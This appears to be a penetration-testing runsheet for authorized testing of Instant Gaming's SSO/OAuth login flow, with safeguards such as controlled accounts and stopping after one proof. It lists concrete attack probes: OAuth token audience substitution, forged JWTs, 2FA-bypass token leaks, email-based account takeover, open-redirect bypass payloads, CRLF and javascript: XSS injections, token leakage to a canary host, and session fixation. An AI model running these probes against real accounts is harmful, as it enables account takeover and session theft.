# Runsheet — News-app SSO/OAuth lane: MINT → REDEEM (consolidated superset)

**Staged 2026-12-10** (this session). **DESK-STAGED — operator fires every request, Burp on, controlled A/B only.** Nothing here was fired; this is a plan.
**2026-12-12 UPDATE — identity-free slice FIRED** (`execution/runsheet-sso-mint-forged-token-2026-12-12.md`): **M4/M5 forged ID token REFUTED**
(alg none / self-signed RS256 / HS256 alg-confusion ×platform ×www — all = garbage rejection); FB garbage → no `need_email`; FB step-2
`confirm_email` w/o step 1 → 404 (state-bound); D3: `/register/` = Google|Facebook|login only; no pre-token `usid` check (M9a open).
**Prereqs simplified:** hand-built app-shaped requests are processed ⇒ **M1 no longer needs a rooted device** and **M2/M3 can use Google OAuth
Playground / FB Graph API Explorer tokens** instead of operator-created apps — IG-audience tokens are captured from IG's own WEB sign-in via
Burp/console. One operator setup session unlocks M1+M2+M3+M6+M9a — checklist in the 12-12 runsheet §NEXT.
Built from the decompiled news app (`recon/mobile-2026-12-10/jadx-full-news/sources/`: `c/q.java`, `com/.../WebViewActivity.java:1044-1058`) + the probe-battery workflow (`wf_3eb190a8-4ba`, 9 agents, each class adversarially verified).

## Coordination & dedup — READ FIRST
- **A parallel session already staged `execution/runsheet-news-sso-token-2026-12-10.md` (T1–T6 = redemption + token hygiene).** That file is **absorbed here as Block C** — do NOT fire its tests twice; fire Block C below (same tests, hardened oracles). I did not modify/delete it.
- **f07 (sibling) = CLOSED "not vulnerable":** the **www** `/en/?redirect=b:<base64>` + `/sign-in/discord/?redirect=` host allowlist (5 host-confusion bypasses refuted). **Do NOT re-walk the www redirect allowlist.** Block B tests the **auth-host `redirect=` and news `redirectTo=`** params (different sinks, untested).
- **f39 (sibling):** IG's `validate_password` accepted ANY OAuth `access_token` (audience NOT verified) but gated only a 2FA toggle → capped Low. **Block A tests the SAME root cause on the `/register/` session-mint sink** (returns a full `sso_token`) → a confirm is High→Critical, not Low.
- In-scope hosts: `auth.instant-gaming.com`, `news.instant-gaming.com`, `www.instant-gaming.com`. Cookies are `Domain=instant-gaming.com` (shared across all three).

## The flow (what we are attacking)
```
native Google/FB OAuth ──► provider access_token
        │
        ▼  POST auth.instant-gaming.com/<lang>/register/        ← MINT (Block A)
            multipart: platform=android, uag=1,
            process=registerFromGoogle|registerFromFacebook,
            usid=<csrf nonce>, access_token=<provider token>, [confirm_email]
            ─► JSON { ok|success, sso_token, user_id, need_email, redirect:"two-factor auth", error }
        │   (c/q.java d(): sso_token EXTRACTED UNCONDITIONALLY; 2FA withheld CLIENT-SIDE only)
        ▼
   auth.instant-gaming.com/?redirect=b:<base64(consumeURL)>     ← REDIRECT (Block B)
        │   consumeURL = news.instant-gaming.com/<lang>/api/authentication/login?sso_token=<t>[&redirectTo=b:<base64>]
        ▼  sets .instant-gaming.com session → 30x to consumeURL
   news …/api/authentication/login?sso_token=<t>                ← REDEEM (Block C)
```

---

## CROSS-CUTTING FIRE DISCIPLINE — applies to EVERY probe (the verifier's make-or-break fixes)
1. **Positive-control gate.** Fire each probe's **baseline** first; it MUST return the documented success (`ok:true` + `user_id=33257291`, or the authed-state oracle). If the baseline fails, the **harness is broken** (wrong Content-Type/boundary, stale cookies, dead token) — fix it; do **NOT** record a refutation.
2. **Content-Type is ambiguous in source.** `c/q.java f()` builds a `MultipartBody` (multipart/form-data) but `e()@L144` also sets a literal `Content-Type: application/x-www-form-urlencoded`. OkHttp most likely clobbers to multipart. **Capture the exact Content-Type + boundary + body bytes from a real Burp'd app login and replay byte-for-byte.** A wrong encoding → server rejects body → false negative on every modified request.
3. **Provider-token liveness.** Google access tokens live ~1h. Re-verify each token LIVE immediately before firing (Google `GET oauth2.googleapis.com/tokeninfo?access_token=…` → read `aud/azp/email/email_verified`; FB `GET graph.facebook.com/debug_token?input_token=…&access_token=EVIL_FB_APP|SECRET` → `app_id/is_valid`). Fire baseline+modified **back-to-back** inside the validity window. (All IdP-side — never the target.)
4. **Cloudflare confounds.** A CF/WAF **403 = blocked-by-control** (retry with encoding/evasion), NOT a clean negative. `__cf_bm` ~30 min, `PHPSESSID` CF-IP-bound ~2–3 min — use **fresh transport cookies per fire**; never read transport-cookie expiry as token TTL.
5. **AUTHED-STATE ORACLE (AUTHED-ORACLE).** `/api/init` does **NOT** echo the numeric uid. Unauth → `content.user={…,avatar_url:null,profile_url:null}`, `user_permissions:null`. **Pre-record A's and B's `profile_url`/`avatar_url` slug**; the oracle = clean jar's `/api/init` becomes that slug + `user_permissions` non-null, cross-checked against `www/en/account` email and a **nickname canary** (set A's nickname = `ig-canary-A-7f3a`). Do NOT use `user_permissions!=null` alone (guest default can false-positive).
6. **New Relic drop rule.** BEFORE any **token-bearing** consume, set a proxy **DROP rule for `bam.nr-data.net` + `nr-data.net`** so A's live token never egresses to a third party even once (G-Tripwire / §10 integrity).
7. **Stop on first positive.** Once a probe's oracle fires, **stop that probe's remaining variants** (no attack request after the oracle — evidence integrity).
8. **Controlled accounts only.** A = attacker uid **33257291**, B = victim uid **33257714**, both operator-owned. **HARD STOP** if any response resolves to a `user_id` outside {33257291, 33257714}. `sso_token` is a credential → only ever A/B tokens, reported never reused. One proof → STOP. Redact tokens/emails/PII.

## SETUP (operator provisions once; all IdP-side setup touches Google/FB, never the target)
- A & B each linked to an operator-owned **Google** AND **Facebook** identity (so `registerFrom*` = returning-login).
- `IG_GOOGLE_CLIENT` / `IG_FB_APP` = IG's own OAuth client/app ids — extract from `recon/mobile-2026-12-10/strings-news.txt` + `auth-landing.html` (no target request).
- `EVIL_GOOGLE_CLIENT` / `EVIL_FB_APP` = **operator-owned** Google Cloud OAuth client + Facebook app (DIFFERENT audience).
- **Token dictionary:** `TOK_IGAUD_{A,B}_{GOOGLE,FB}` (captured off-wire from a real app login for A/B); `TOK_EVILAUD_{A,B}_{GOOGLE,FB}` (mint from the EVIL apps authorized by the controlled identities).
- **One 2FA-ENABLED controlled account** (for M1).
- `CANARY` = operator OAST/Collaborator (+ wildcard DNS for the suffix variant; an operator IDN/punycode host for the IDN variant). Second **operator-owned egress IP** (VPN/host) for IP-binding tests.
- `A_SESSION` + `A_USID` captured together from `GET auth.instant-gaming.com/en/` (`<meta name="ig-usid">`).
- **base64 recipe** for `redirect`/`redirectTo`: `value = "b:" + base64_STANDARD(url)` with `=` padding stripped, no wrap (Android flag 3); then percent-encode (unreserved only) so `+`→`%2B`, `/`→`%2F`, `b:`→`b%3A`. Helper: `python3 -c "import base64,urllib.parse as u;print('redirect=b%3A'+u.quote(base64.b64encode(b'https://TARGET/').decode().rstrip('=')))"`

---

## BLOCK A — MINT-side attacks (NET-NEW; not in T1–T6; highest value)
All: `POST https://auth.instant-gaming.com/en/register/`, headers+body per SETUP template, baseline = A's IG-audience token resolving to `user_id=33257291`.

> **Burp-ready drill-down for M0+M1:** `execution/card-M0-M1-2fa-body-leak-2026-12-10.md` — byte-exact mint request, prerequisites (system-CA/unpin, linked social identities, 2FA-on-B), the full M1 oracle + false-positive battery, all adversarially verified (workflow `wf_c00b06ba-e20`). Fire M0/M1 from that card; this runsheet stays the strategic plan.

### [M0] Mint baseline + positive control
- **Baseline:** body `platform=android|uag=1|process=registerFromGoogle|usid=<A_USID>|access_token=<TOK_IGAUD_A_GOOGLE>` → expect `{ok:true, sso_token, user_id:"33257291"}` (or `success+need_email` → M6 step 2). Gates every Block-A probe.
- **Control:** garbage `access_token` → expect `error`/reject (proves the endpoint validates).

### [M1] ★PRIORITY 1 — 2FA-response-body `sso_token` leak (client-side-only gate)
- **Source basis:** `c/q.java d()` extracts `sso_token` from the JSON regardless, and routes to the 2FA UI (`dVar.a()`) only because the *client* reads `redirect=="two-factor auth"`. If the server **also** returns `sso_token` on a 2FA-required login, a raw attacker reads it and skips 2FA.
- **Baseline:** mint for a **non-2FA** controlled account → note `sso_token` present, no `redirect:"two-factor auth"`.
- **Modified (1-var = the account's 2FA state):** mint with the **2FA-ENABLED** controlled account's provider token. Read the **raw JSON**.
- **VULN:** JSON contains a non-empty `sso_token` **alongside** `redirect:"two-factor auth"` → redeem that token at Block C consume → authed **without** completing 2FA. **Ceiling: High/Critical (2FA bypass → full session).**
- **NOT-VULN:** `sso_token` absent/empty when `redirect:"two-factor auth"` → gate is server-side. Clean negative.
- **Ladder:** leaked token → Block C [T1] consume in a clean jar → AUTHED-ORACLE as the 2FA account → STOP at one authed read.

> **Burp-ready drill-down for M2+M3:** `execution/card-M2-M3-oauth-audience-confusion-2026-12-10.md` — byte-exact per-lane requests, operator-side wrong-aud/wrong-app token acquisition, raw-JSON oracle + full FP battery, adversarially verified (workflow `wf_5f1915f5-920`, 8 agents). Refinements over this block: Google `access_token` is an **id_token (JWT)** so the check is decode-the-`aud` (expected = `google_web_client_id` strings.xml:151, *not* tokeninfo on an access_token); **`usid` = the server-issued page value (`<meta ig-usid>`), NOT the PHPSESSID** (corrects the M0 card); a clean **refute needs a green rig-positive on the same app-less harness** (else `blocked-by-harness`, never refuted); score ATO **only** on `ok:true`+`user_id` (a `success:true`+`need_email` response is account-creation, never takeover); run the **mass-assignment confound** (inject `user_id`/`ok`) before scoring B-takeover; M2 relies on **Google `sub` being cross-client-stable** (verify by decoding both tokens).

### [M2] ★PRIORITY 2 — Google `access_token` audience substitution (f39 root cause, full-session sink)
- **Baseline:** `…access_token=<TOK_IGAUD_A_GOOGLE>` → `ok:true, user_id:"33257291"`.
- **Modified (1-var = the OAuth client the token was minted for):** `access_token=<TOK_EVILAUD_A_GOOGLE>` (same Google identity G_A, same scopes, token issued to **EVIL_GOOGLE_CLIENT**).
- **VULN:** `ok:true` + `sso_token` + `user_id:"33257291"` → server never cross-checks `aud` → **audience confusion**. **NOT-VULN:** non-empty `error`/no sso_token → `aud` verified (record the error string).
- **Ladder:** re-fire with `TOK_EVILAUD_B_GOOGLE` → `user_id:"33257714"` + B's `sso_token` → Block C consume in a clean attacker jar → AUTHED-ORACLE as B → **full ATO**. Precondition = attacker holds a victim-identity token minted via their own app (victim logged into attacker's Google app). Sev **High** (CVSS ~8.1).

### [M3] Facebook `access_token` audience substitution (twin of M2)
- Same shape, `process=registerFromFacebook`, baseline `TOK_IGAUD_A_FB` → modified `TOK_EVILAUD_A_FB` (issued to EVIL_FB_APP). **Confound (verifier):** FB uses app-scoped IDs, so the same person has a different `id` under EVIL_FB_APP → a reject may mean app-scoped-ID keying, not `app_id` verification. Interpret with M7 (email-keying). Cross-check `app_id` out-of-band via `debug_token`.

### [M4] Provider-verification existence — forged / expired token
- **Modified-a (1-var = token validity):** `access_token=ya29.FORGED-NEVER-ISSUED` (inert string of the right shape). **VULN:** `ok:true`+`sso_token` → **no provider verification = auth bypass (Critical)**. Realistic no-verify signal is a resolution error/500, so also run **Modified-b (CO-PRIMARY):** a real token then **revoked/expired** at the IdP → if still accepted, stale/no-liveness check (reportable).

### [M5] JWT forgery in the `access_token` field (alg=none → RS256↔HS256 → kid)
- Only if a captured baseline value is (or the server branches on) a JWT id_token. **Modified:** `access_token=<forged JWT>` header `{"alg":"none"}`, payload `{iss:accounts.google.com, aud:IG_GOOGLE_CLIENT, email:<B op-mailbox>, email_verified:true, sub:<B's real Google sub via tokeninfo>, exp:<future>}`, empty sig. **VULN:** `ok:true`+`user_id:"33257714"` → trusts unsigned JWT (Critical). Then RS256→HS256 key-confusion + kid-path-traversal (arsenal / auth-bypass skill).

### [M6] ★ confirm_email client-supplied-email trust (need_email → pre-hijack/ATO, **no victim token needed**)
- **Two-step.** Step 1: `process=registerFromGoogle|access_token=<TOK_IGAUD_A_GOOGLE>`, **no** confirm_email → expect `success:true`+`need_email`. Step 2 baseline: resend + `confirm_email=<A's own email>` → `ok:true,user_id:"33257291"`.
- **Modified (1-var = confirm_email):** step 2 with `confirm_email=<B's email>`, **A's provider token unchanged**.
- **VULN:** `ok:true`+`sso_token`+`user_id:"33257714"` → session bound to the **client-supplied email**, not the token identity → **account pre-hijack/ATO with only the victim's email, zero victim interaction (Critical, CVSS ~9.x)**. **NOT-VULN:** resolves to `33257291` / mismatch rejected. Treat "email already in use" as **inconclusive** (uniqueness constraint), not a refutation. Also run a **fresh-operator-mailbox** co-primary (no existing IG account) to cleanly separate account-creation from takeover.

### [M7] Cross-provider email collision / email_verified not enforced
- **Modified:** `process=registerFromFacebook|access_token=<TOK for F_COLLIDE>` where F_COLLIDE is an operator FB identity whose profile email = **B's Google email** (but is NOT B's linked FB). **VULN:** `user_id:"33257714"` → IG merges on email across providers without `email_verified` → email-collision takeover (High→Critical).

### [M8] process ↔ token-provider mismatch (verification-routing confusion)
- **Modified (1-var = process):** `process=registerFromFacebook` with `access_token=<TOK_IGAUD_A_GOOGLE>` (Google token under FB process). **VULN:** `ok:true`+`sso_token` despite mismatch — ESPECIALLY if `user_id` diverges (namespace confusion). Most likely clean reject.

### [M9] usid CSRF requirement + session-binding (login-CSRF primitive)
- **M9a (1-var = usid presence):** OMIT the `usid` field entirely. **VULN:** `ok:true`+`sso_token` with no usid → mint has no CSRF token → login-CSRF. **M9b (1-var = session):** send A_USID under a **fresh pre-captured PHPSESSID** (not A_SESSION). **VULN:** accepted → usid not session-bound (reusable nonce). Note: `usid` is publicly fetchable from any page's `<meta ig-usid>`, so a cross-site attacker always holds one — chains with M6 to silent forced-login/pre-hijack.

---

## BLOCK B — open redirect → token-leak → ATO (`redirect=` on auth, `redirectTo=` on news)
Both carry `b:`+standard-base64 targets (SETUP recipe). **Reachable by a crafted link to a logged-in IG victim — no app needed.**

### [R0] Liveness + wrapper-decode + mode classification
- **Modified:** `GET https://auth.instant-gaming.com/?redirect=b%3AaHR0cHM6Ly9uZXdzLmluc3RhbnQtZ2FtaW5nLmNvbS9lbi8` (decodes to `https://news.instant-gaming.com/en/`). Fire (a) logged-out `curl -sI`, (b) logged-in-A browser.
- **Oracle (liveness, not a vuln):** 302 `Location: …/en/` (server mode → read `Location` later) **OR** logged-in SPA navigates there (client mode → read final browser URL later). Picks the oracle mode for R1+.

### [R1] Host-allowlist presence (plain canary absolute)
- **Baseline = R0 modified. Modified (1-var = decoded host):** `redirect=b:<base64(https://CANARY/en/)>`. **VULN:** final nav/`Location` → CANARY + OAST inbound hit → **open redirect on the trusted auth host (no allowlist)** — skip the bypass battery. **NOT-VULN:** forced to an IG host / rejected, OAST silent → allowlist present → run R2.

### [R2] Allowlist-bypass battery (fire only if R1 negative; STOP on first canary hit)
Baseline each against the plain-canary form; single delta = the bypass token.
| # | Decoded target (before b:+base64) | Beats |
|---|---|---|
| A2 | `//CANARY/en/` | scheme-keyed allowlist |
| A3 | `https:CANARY/en/` (no `//`) | authority-marker parser gap |
| A4 | `https://news.instant-gaming.com@CANARY/en/` | userinfo (verify FINAL browser nav, not server accept) |
| A5 | `https://news.instant-gaming.com.CANARY/en/` | prefix/startswith (needs CANARY wildcard DNS) |
| A6 | `https://CANARY/.instant-gaming.com/en/` | `contains("instant-gaming.com")` substring |
| A7 | `https://news.instant-gaming.com\@CANARY/` and `https:\\CANARY/` | backslash normalization (baseline A7a vs A4) |
| A8 | punycode/IDN CANARY (operator IDN host) | unicode host confusion |
| A11 | `redirect=b:<base64("b:"+base64(https://CANARY))>` | double-wrap / re-decode |
| A-PP | two `redirect=` params (legit+canary, both orderings) | HPP last/first-wins |
| A12 | CRLF after `/en/` + benign `X-Canary:` marker | header-injection / response-splitting (benign marker only) |

### [R3] Same battery on news `redirectTo=`
`GET https://news.instant-gaming.com/en/api/authentication/login?sso_token=<fresh A token>&redirectTo=b:<base64(target)>`. **Add a session-established sub-assertion** (AUTHED-ORACLE) to every fire so a "no canary hit" is attributable to the allowlist, not a dead/expired token. Mint+fire atomically from the same client/IP.

### [R-ESC] Token-leak escalation (the reason open-redirect here is Critical, not Low)
- **ESC2 (primary):** when the redirect is honored, inspect the final target URL — does the auth host **append/decorate** a token/code/ticket (ANY high-entropy, token-shaped param, not a fixed name list)? If so → **victim `sso_token` leaked to CANARY**.
- **ESC1 (conditional):** Referer leak of the token-bearing URL to CANARY — likely stripped by default `strict-origin-when-cross-origin`; record the response `Referrer-Policy`.
- **ESC3 (Low↔Critical hinge):** replay the leaked token from a clean attacker client/second IP (isolate source-IP as the single variable if negative — attribute to CF-IP-binding vs single-use/TTL).
- **ESC4 (ceiling):** deliver the crafted link to **controlled B**; B's click leaks B's token → redeem → one authed-as-B read → STOP. (Delivery via the news `IGABridge` is a **separate** vector, gated on an independent proof of the bridge's missing origin-check — do not present as one chain.)

### [R-XSS] scheme-exec → DOM-XSS in the authenticated WebView
- Place `javascript:`/`data:` and parser-differential forms (`new URL().pathname`, arsenal **T-0015**; keyword-WAF split **T-0016**) in the decoded `redirect=`/`redirectTo=` target. **Oracle:** benign DOM marker / `console.log` executes in the authed `.instant-gaming.com` WebView (NEVER a native `alert/confirm/prompt` — it freezes automation).

---

## BLOCK C — redemption + token hygiene (ABSORBS `runsheet-news-sso-token-2026-12-10.md` T1–T6; fire ONCE)
Token source: capture A's own fresh `sso_token` from the Burp'd mint/login JSON (`c/q.java` returns it). Apply the NR drop rule (§6) and AUTHED-ORACLE (§5) throughout.
- **C1 (=T1) Baseline redeem:** `GET news…/api/authentication/login?sso_token=<A_fresh>` in a clean A jar → AUTHED-ORACLE fires. Control: garbage token → reject.
- **C2 (=T2) Single-use/replay:** re-consume the same token in a fresh clean jar → accepted = replayable. (Sequence AFTER C4/TTL so single-use vs expiry is distinguishable; fire within the measured TTL.)
- **C3 (=T3) TTL:** fresh token per bucket {60s,5m,15m,30m,2h,24h}, FIRST consume after delay, **fresh transport cookies per fire**.
- **C4 (=T4) Bearer vs bound — THE key test:** redeem **A's** token in a **fresh B browser** (clean jar, fresh `__cf_bm`) → AUTHED-ORACLE as A ⇒ portable bearer (High when paired with any leak). Sub-tests: **IP-binding** (second egress IP, per-IP fresh transport cookies) and **UA-binding** (desktop Chrome UA).
- **C5 Non-revocation:** hold an un-consumed token through exactly one event — A logout / A re-login (new token) / A password-change — then FIRST-consume it. Still authed ⇒ stale-token persistence (**password-change non-revocation = High**).
- **C6 Structure/forgeability:** decode the token (JWT? reversible struct? opaque nonce?). If forgeable, ONE active forge (A→B uid) consume → AUTHED-ORACLE as B = **Critical**. CF 403 = blocked-by-control (retry w/ evasion), not "not forgeable".
- **C7 No-CSRF-gate on consume GET:** re-fire C1 with cross-site context (`Sec-Fetch-Site: cross-site`, `Referer: CANARY`, **omit Origin** to match a real top-level GET nav). Still authed ⇒ consume is cross-site-triggerable (enables R-ESC4 / login-CSRF). Also test the **auth-host wrapper** path, not just the direct consume.
- **C8 SID fixation:** does a valid consume rotate `PHPSESSID`? Does the server adopt a client-supplied `PHPSESSID=deadbeef…`? Non-rotation + adoption + a shared-domain cookie-set primitive = classic fixation.
- **C9 NR-RUM token exfil:** ONLY if a **token-bearing URL renders** (auth-wrapper renders Vue+NR, or consume returns 200-HTML not 302). Grep the full NR beacon (URL+query+body+headers) for the raw `sso_token` or its base64 fragment. **NR drop rule stays on — inspect in-proxy, do not let it egress.**

---

## BLOCK D — second-tier / completeness (cheap, lower prior; fire after A–C)
- **D1 shop www mint:** re-run Block A against `POST www.instant-gaming.com/<lang>/register/` (shop `host_service_auth_api`=www; ships its own `c/q.java`) — single variable = host; may verify differently.
- **D2 cross-app mint×consume matrix:** mint at www, redeem at news (and vice-versa) → token not audience-bound to its minting app = mint-in-laxer/consume-in-stricter.
- **D3 process-namespace enum:** `process=registerFromApple|registerFromDiscord|registerFromSteam|validate_password|prelogin|login|registerFromEmail` with an A token → any branch minting a usable `sso_token`/`need_email`.
- **D4 oauth-skips-2fa:** `registerFromGoogle` on a 2FA-enabled account — does it return `success`+`sso_token` with no 2FA flag (OAuth silently satisfies 2FA)? (pairs with M1)
- **D5 confirm_email on first call + re-verify on resubmit** (is the token re-checked against confirm_email?).
- **D6 mint mass-assignment:** inject response-shaped keys into the request body (`user_id=<B>`, `ok=true`, `success=true`, `need_email=`, `redirect=`) → server honoring `user_id` or a `success` flag = short-circuit.
- **D7 platform/uag tampering:** `platform=android→web|ios`, `uag=1→0|omit` → different verification/CSRF/email branch.
- **D8 `<lang>` path manipulation:** `../`, `%2e%2e`, overlong, reflection.
- **D9 need_email existence-enumeration oracle** (new vs existing identity differential — Info/Low; feeds M6/M7 targeting).
- **D10 mobile (separate, 2nd-app vectors):** `redirectTo` deeplink provenance (`f12920z` set from an inbound deeplink, NOT host-gated by `o.d/p.d`); `fbconnect://cct.com.instantgaming.android.news` custom-scheme hijack by a sibling app; `GET news.instant-gaming.com/.well-known/assetlinks.json` (absent or cert fp ≠ signer `AA:F0:A5:80…` → autoVerify fails → deeplink hijack).
- **D11 shared-domain cookie-tossing fixation:** set `PHPSESSID` `Domain=instant-gaming.com` from any sibling subdomain → auth consume adopts it (no rotation) → victim authenticates onto an attacker-known SID.
- **D12 web OAuth `redirect_uri` allowlist** on `auth.instant-gaming.com` (client_id present) — exact vs prefix vs subdomain vs path-append (auth-code/token leak). Distinct from the native mint.
- **D13 IGABridge SSO-exfil amplifier** (contingent on XSS on an allowlisted IG origin): `sendMessage({dataType:LOGIN_GOOGLE,data:{redirect_url:<canary>}})` routes the native login token; `{USER_DATA,{user_id,usid}}` poisons stored identity. Chain-only.

---

## FIRE ORDER (dependency-aware)
1. **M0** capture exact mint request + positive control. **M1** 2FA-body leak (cheapest high-value).
2. Provision EVIL apps + token dictionary → **M2, M3, M4, M5** (audience/forgery).
3. **M6, M7** (email trust/collision — need only controlled emails, no victim token).
4. **Block C** (redeem A's token: C1→C4 hygiene, C5 revocation, C6 forge, C7 CSRF, C8 fixation, C9 NR).
5. **Block B** (R0→R1→R2/R3 bypass → R-ESC token-leak → R-XSS).
6. **M8, M9** + **Block D** extras.

## ESCALATION CEILING (honest)
Any mint forgery (M1/M2/M3/M4/M5/M6/M7) **or** a redeem-side leak (Block B R-ESC + Block C C4 bearer) → capture/forge a **B** session → **one** authenticated-as-B read (account name/email renders) → **STOP** (no data pull, no state change, no payments). The **validator** sets severity from the demonstrated reach; finder never sets it. Preconditions recorded separately from impact.

## FLOOR / WRITE-BACK
- Operator fires every request; Burp on; controlled A/B only; benign CANARY (operator-owned), redirects never followed to a real third party; NR drop rule on for token-bearing fires; manual low-volume. HARD STOP on any foreign `user_id`. One proof → STOP.
- Disposition (`confirmed / refuted / unreached / blocked-by-control`) + the exact observed `error` strings → `notes.md` + `hunt-memory/journal.jsonl`; write-back the OAuth-audience result to arsenal **T-0014** (add-login/SSO route) and record whether this is the f39 root cause on a higher-impact sink.
